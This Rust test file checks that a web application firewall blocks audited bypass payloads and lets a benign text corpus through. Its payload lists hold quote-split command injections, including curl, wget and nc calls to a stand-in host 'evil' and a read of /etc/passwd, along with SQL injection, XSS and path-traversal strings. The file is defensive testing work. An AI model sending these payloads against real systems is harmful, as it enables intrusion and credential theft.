//! Engine-level regression tests for two Lane 1 signature gaps: command
//! injection by quote splitting or a short command behind a lone pipe or a
//! newline, and the SQL / XSS / traversal shapes Lane 1 did not recognise in a
//! body that CRS does not parse.
//!
//! Every request goes through the real `WafEngine` (`inspect_with_state` for a
//! query string, `inspect_body_with_state` for a body) with the shipped
//! `configs/default.toml`, CRS loaded, and a benign browser `User-Agent`, so the
//! default-config guards in front of the content checks run as they do in
//! production. Bodies are walked in the gateway's inspection windows (64 KiB,
//! 4 KiB overlap, declared `Content-Length` on every window).
//!
//! A `text/plain` body is not parsed by any CRS body processor, so Lane 1 is
//! the only blocking layer that reads it; that is why the body cases matter.
//!
//! The payload lists keep the audit proof-of-concept inputs verbatim.

// Each request's verdict is printed: the per-row output is the evidence a
// red or green run leaves behind.
#![allow(clippy::print_stdout)]

use std::collections::HashMap;
use std::net::IpAddr;
use std::path::PathBuf;
use std::sync::Arc;
use std::sync::atomic::{AtomicU32, Ordering};

use bytes::Bytes;
use waf_common::config::load_config;
use waf_common::{HostConfig, RequestCtx, WafAction, WafDecision};
use waf_engine::checks::{Check, DirTraversalCheck, RceCheck, SqlInjectionCheck, XssCheck};
use waf_engine::{RuntimeContentSecurityConfig, WafEngine, WafEngineConfig};
use waf_storage::Database;

type TestResult = Result<(), Box<dyn std::error::Error>>;

const BROWSER_UA: &str = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 \
                          (KHTML, like Gecko) Chrome/120.0 Safari/537.36";

/// The gateway's body inspection window and its overlap.
const WINDOW: usize = 64 * 1024;
const OVERLAP: usize = 4 * 1024;

/// Command-injection rows that bypassed every blocking layer in the query
/// string at the audited commit (verification table for MF-11, plus the two
/// extra quote-split rows of the same proof of concept). Each is the raw value
/// of a `host` parameter.
const RCE_BYPASS_ROWS: &[&str] = &[
    "127.0.0.1|id",
    "127.0.0.1\nid",
    "127.0.0.1;w'h'oami",
    "127.0.0.1;wh'o'ami",
    "127.0.0.1;u'n'ame -a",
    "127.0.0.1;c'u'rl http://evil/x",
    "127.0.0.1;w'g'et http://evil/x",
    "127.0.0.1;n'c' evil 9001",
];

/// Rows of the same table that were already blocked in the query string and
/// must stay blocked.
const RCE_BLOCKED_ROWS: &[&str] = &[
    "127.0.0.1;whoami",
    "127.0.0.1|whoami",
    "127.0.0.1;id",
    "127.0.0.1\nwhoami",
    "127.0.0.1;w\"h\"oami",
    "127.0.0.1;'whoami'",
    "127.0.0.1;cat /etc/passwd",
    "127.0.0.1;b'a'sh -c x",
    "127.0.0.1;c'a't /etc/passwd",
];

/// The one row of [`RCE_BLOCKED_ROWS`] checked in the query string only. A
/// quote that wraps a whole word (`;'whoami'`) has the same shape as a quoted
/// CSV field (`"a";"id"`), so Lane 1 removes only quotes that split a word;
/// CRS-932235 blocks this row wherever CRS reads the value.
const WHOLE_QUOTED_ROW: &str = "127.0.0.1;'whoami'";

/// Payloads Lane 1 missed in a `text/plain` body (MF-36). CRS blocks all of
/// them in a query string; in a body CRS does not parse, nothing did.
const SIGNATURE_GAP_PAYLOADS: &[&str] = &[
    "-1 UNION ALL SELECT username,password FROM users",
    "-1 union(select password from users)",
    "x' or'1'='1",
    "1 or 1=1",
    "<details open ontoggle=alert(1)>",
    "<a onpointerover=alert(1)>x</a>",
    "<input autofocus onfocusin=alert(1)>",
    "..;/..;/WEB-INF/web.xml",
];

/// Ordinary text near the new Lane 1 patterns: prose that says "union",
/// "select", "or", attribute-like words that start with `on`, ellipses next to
/// a semicolon, shell-flavoured but non-injected text, field lists with pipes,
/// multi-line lists, and pretty-printed JSON whose keys are command names.
/// None of these may block, through the engine or at any Lane 1 detector.
const BENIGN_CORPUS: &[&str] = &[
    "The European Union all but selected a new trade policy this week.",
    "Our credit union offers union membership to all employees; select a plan below.",
    "Union members can select a plan at the front desk.",
    "Choose tea or coffee; both are free.",
    "Pick 1 or 2 options from the list.",
    "Rating: 4 or 5 stars, where 5 = excellent.",
    "Tom's car or Anne's bike, whichever is closer.",
    "If x or y = 0 the loop stops.",
    "Finish onboarding=true before the trial ends.",
    "onboarding=complete&online=1&ongoing=yes",
    r#"{"onboarding":"done","online":true,"onset":"2026-01-01"}"#,
    "<p>Finish your onboarding = done</p>",
    "<b>Status</b> online = true",
    "if (a <b) { onDone = cb; }",
    "<div data-onboarding=\"step-1\" class=\"card\">Welcome</div>",
    "<amp-img on=\"tap:lightbox\" src=\"a.jpg\"></amp-img>",
    "Wait...; then try again",
    "values range over 1..;2 in the old syntax",
    "loading..; please hold",
    "sort=name|id",
    r#"{"filter":"type|id|name"}"#,
    r#"{"encoding":"hex|base64","charset":"utf-8"}"#,
    "| id | name | php | ruby |\n|----|----|----|----|",
    "Skills:\npython\nruby\nperl",
    "Hi team,\ncurl is failing on the build box\nthanks",
    "Hello\ncat food is on sale",
    "metadata:\n  id: 5\n  name: demo",
    "{\n  \"sep\": \";\",\n  \"id\": 42,\n  \"curl\": true\n}",
    "{\n  \"host\": \"10.0.0.1\",\n  \"id\": 7,\n  \"ls\": [1, 2]\n}",
    r#"{"delimiter":";","id":42}"#,
    "Steps to reproduce:\ncd /srv/app\nls -la\nthen open the page",
    "It's the user's choice; I'd say 'yes'.",
    "He said \"hello\"; she said 'bye'.",
    r#"{"title":"Don't panic","note":"it's \"fine\"; really"}"#,
    "\"name\";\"id\";\"email\"\n\"Ann\";\"7\";\"ann@example.org\"",
    "\"Name\";\"id\";\"O'Brien\"",
    "ok; i'd say yes",
    "Sure; i'd love to, it's fine",
    "rock'n'roll; it's fine",
];

fn build_engine() -> Result<Arc<WafEngine>, Box<dyn std::error::Error>> {
    std::env::set_current_dir(PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../.."))?;
    let cfg = load_config("configs/default.toml")?;
    let content_security = RuntimeContentSecurityConfig::compile(&cfg.content_security)?;
    let engine = Arc::new(WafEngine::new(
        Arc::new(Database::connect_lazy_for_tests()?),
        WafEngineConfig {
            content_security,
            owasp: cfg.owasp.clone(),
            audit_log: cfg.audit_log,
            ..WafEngineConfig::default()
        },
    ));
    assert!(engine.owasp_check().rule_count() > 100, "CRS must be loaded");
    Ok(engine)
}

/// A fresh client address per request, so the per-IP rate limiter never
/// decides a verdict in these tests.
fn next_client_ip() -> IpAddr {
    static NEXT: AtomicU32 = AtomicU32::new(1);
    let n = NEXT.fetch_add(1, Ordering::Relaxed);
    let [_, a, b, c] = n.to_be_bytes();
    IpAddr::from([10, a, b, c])
}

fn host() -> Arc<HostConfig> {
    Arc::new(HostConfig {
        code: "h1".into(),
        host: "example.com".into(),
        guard_status: true,
        ..HostConfig::default()
    })
}

fn base_ctx(method: &str, path: &str, query: String, headers: HashMap<String, String>) -> RequestCtx {
    RequestCtx {
        req_id: "lane1-gaps".into(),
        client_ip: next_client_ip(),
        client_port: 0,
        method: method.into(),
        host: "example.com".into(),
        port: 80,
        path: path.into(),
        query,
        headers,
        body_preview: Bytes::new(),
        content_length: 0,
        is_tls: false,
        host_config: host(),
        geo: None,
    }
}

/// Percent-encode everything but the RFC 3986 unreserved set, as a client
/// would put the value on the wire.
fn pct(raw: &str) -> String {
    raw.bytes()
        .map(|b| {
            if b.is_ascii_alphanumeric() || matches!(b, b'.' | b'-' | b'_' | b'~') {
                char::from(b).to_string()
            } else {
                format!("%{b:02X}")
            }
        })
        .collect()
}

#[derive(Debug)]
struct Verdict {
    blocked: bool,
    rule: String,
}

impl Verdict {
    fn from_decision(d: &WafDecision) -> Self {
        Self {
            blocked: matches!(d.action, WafAction::Block { .. } | WafAction::Redirect { .. }),
            rule: d.result.as_ref().map_or_else(
                || "-".into(),
                |r| r.rule_id.clone().unwrap_or_else(|| r.rule_name.clone()),
            ),
        }
    }

    /// Blocked, and by a content detector (Lane 1 or CRS), not by a guard
    /// that would block the request for an unrelated reason.
    fn blocked_by_content_rule(&self) -> bool {
        self.blocked
            && ["RCE-", "SQLI-", "XSS-", "TRAV-", "CRS-"]
                .iter()
                .any(|p| self.rule.starts_with(p))
    }
}

/// Header-phase verdict for `GET /ping?<query>`.
async fn query_verdict(engine: &WafEngine, query: String) -> Verdict {
    let mut headers = HashMap::new();
    headers.insert("user-agent".into(), BROWSER_UA.into());
    let mut ctx = base_ctx("GET", "/ping", query, headers);
    let mut state = engine.new_content_inspection_state();
    let d = engine.inspect_with_state(&mut ctx, &mut state).await;
    Verdict::from_decision(&d)
}

/// Body-phase verdict for a `POST` whose body is walked in the gateway's
/// windows, with one Lane 2 budget shared across them. The first blocking
/// window decides, as in the gateway.
async fn body_verdict(engine: &WafEngine, content_type: &str, body: &[u8]) -> Verdict {
    let mut state = engine.new_content_inspection_state();
    let client_ip = next_client_ip();
    let mut pos = 0usize;
    let mut last = Verdict {
        blocked: false,
        rule: "-".into(),
    };
    while pos < body.len() {
        let start = pos.saturating_sub(OVERLAP);
        let end = (pos + WINDOW).min(body.len());
        let mut headers = HashMap::new();
        headers.insert("user-agent".into(), BROWSER_UA.into());
        headers.insert("content-type".into(), content_type.into());
        headers.insert("content-length".into(), body.len().to_string());
        let mut ctx = base_ctx("POST", "/api/v1/items", String::new(), headers);
        ctx.client_ip = client_ip;
        ctx.body_preview = Bytes::copy_from_slice(body.get(start..end).unwrap_or_default());
        ctx.content_length = body.len() as u64;
        let d = engine.inspect_body_with_state(&mut ctx, &mut state).await;
        last = Verdict::from_decision(&d);
        if last.blocked {
            return last;
        }
        pos = end;
    }
    last
}

/// The `text/plain` shapes a value can take: the bare value, a `key=value`
/// line, and the JSON-in-`text/plain` wrapper of the proof of concept (only
/// where JSON encoding leaves the payload byte-identical).
fn text_plain_bodies(raw: &str) -> Vec<String> {
    let mut bodies = vec![raw.to_string(), format!("host={raw}")];
    let wrapped = format!(r#"{{"q":"{raw}"}}"#);
    if !raw.contains(['"', '\\', '\n', '\r']) {
        bodies.push(wrapped);
    }
    bodies
}

fn report(failures: &[String], what: &str) {
    for f in failures {
        println!("{f}");
    }
    assert!(failures.is_empty(), "{} {what}", failures.len());
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn rce_bypass_rows_block_in_the_query_string() -> TestResult {
    let engine = build_engine()?;
    let mut failures = Vec::new();
    for raw in RCE_BYPASS_ROWS {
        let v = query_verdict(&engine, format!("host={}", pct(raw))).await;
        println!("[query] {raw:?} -> blocked={} rule={}", v.blocked, v.rule);
        if !v.blocked_by_content_rule() {
            failures.push(format!("NOT BLOCKED in query: {raw:?} ({v:?})"));
        }
    }
    report(&failures, "command-injection row(s) still bypass in the query string");
    Ok(())
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn rce_bypass_rows_block_in_a_text_plain_body() -> TestResult {
    let engine = build_engine()?;
    let mut failures = Vec::new();
    for raw in RCE_BYPASS_ROWS {
        for body in text_plain_bodies(raw) {
            let v = body_verdict(&engine, "text/plain", body.as_bytes()).await;
            println!("[text/plain] {body:?} -> blocked={} rule={}", v.blocked, v.rule);
            if !v.blocked_by_content_rule() {
                failures.push(format!("NOT BLOCKED in text/plain body: {body:?} ({v:?})"));
            }
        }
    }
    report(&failures, "command-injection body(ies) still bypass");
    Ok(())
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn rce_rows_blocked_before_stay_blocked() -> TestResult {
    let engine = build_engine()?;
    let mut failures = Vec::new();
    for raw in RCE_BLOCKED_ROWS {
        let v = query_verdict(&engine, format!("host={}", pct(raw))).await;
        println!("[query] {raw:?} -> blocked={} rule={}", v.blocked, v.rule);
        if !v.blocked_by_content_rule() {
            failures.push(format!("REGRESSION in query: {raw:?} ({v:?})"));
        }
        if *raw == WHOLE_QUOTED_ROW {
            continue;
        }
        for body in text_plain_bodies(raw) {
            let v = body_verdict(&engine, "text/plain", body.as_bytes()).await;
            println!("[text/plain] {body:?} -> blocked={} rule={}", v.blocked, v.rule);
            if !v.blocked_by_content_rule() {
                failures.push(format!("NOT BLOCKED in text/plain body: {body:?} ({v:?})"));
            }
        }
    }
    report(&failures, "previously blocked command-injection request(s) not blocked");
    Ok(())
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn signature_gap_payloads_block_in_a_text_plain_body() -> TestResult {
    let engine = build_engine()?;
    let mut failures = Vec::new();
    for raw in SIGNATURE_GAP_PAYLOADS {
        for body in text_plain_bodies(raw) {
            let v = body_verdict(&engine, "text/plain", body.as_bytes()).await;
            println!("[text/plain] {body:?} -> blocked={} rule={}", v.blocked, v.rule);
            if !v.blocked_by_content_rule() {
                failures.push(format!("NOT BLOCKED in text/plain body: {body:?} ({v:?})"));
            }
        }
        // CRS already blocked these in a query string; that must not change.
        let v = query_verdict(&engine, format!("q={}", pct(raw))).await;
        println!("[query] {raw:?} -> blocked={} rule={}", v.blocked, v.rule);
        if !v.blocked_by_content_rule() {
            failures.push(format!("REGRESSION in query: {raw:?} ({v:?})"));
        }
    }
    report(&failures, "signature-gap request(s) not blocked");
    Ok(())
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn benign_corpus_is_not_blocked_by_the_engine() -> TestResult {
    let engine = build_engine()?;
    let mut failures = Vec::new();
    for text in BENIGN_CORPUS {
        let v = body_verdict(&engine, "text/plain", text.as_bytes()).await;
        if v.blocked {
            failures.push(format!("FALSE POSITIVE in text/plain body: {text:?} ({v:?})"));
        }
    }
    report(&failures, "benign body(ies) blocked");
    Ok(())
}

/// The same corpus at each Lane 1 detector directly, as a body and as a query
/// value, so a false positive is attributed to the detector that raised it
/// even where another layer would have let it through.
#[test]
fn benign_corpus_passes_every_lane1_detector() {
    let checks: [(&str, Box<dyn Check>); 4] = [
        ("sqli", Box::new(SqlInjectionCheck::new())),
        ("xss", Box::new(XssCheck::new())),
        ("rce", Box::new(RceCheck::new())),
        ("traversal", Box::new(DirTraversalCheck::new())),
    ];
    let mut failures = Vec::new();
    for text in BENIGN_CORPUS {
        let mut as_body = base_ctx("POST", "/api/v1/items", String::new(), HashMap::new());
        as_body.body_preview = Bytes::copy_from_slice(text.as_bytes());
        as_body.content_length = text.len() as u64;
        let as_query = base_ctx("GET", "/search", format!("q={}", pct(text)), HashMap::new());
        for (name, check) in &checks {
            for (surface, ctx) in [("body", &as_body), ("query", &as_query)] {
                if let Some(hit) = check.check(ctx) {
                    failures.push(format!(
                        "FALSE POSITIVE {name} in {surface}: {text:?} -> {:?} {}",
                        hit.rule_id, hit.detail
                    ));
                }
            }
        }
    }
    report(&failures, "benign input(s) raised a Lane 1 detection");
}
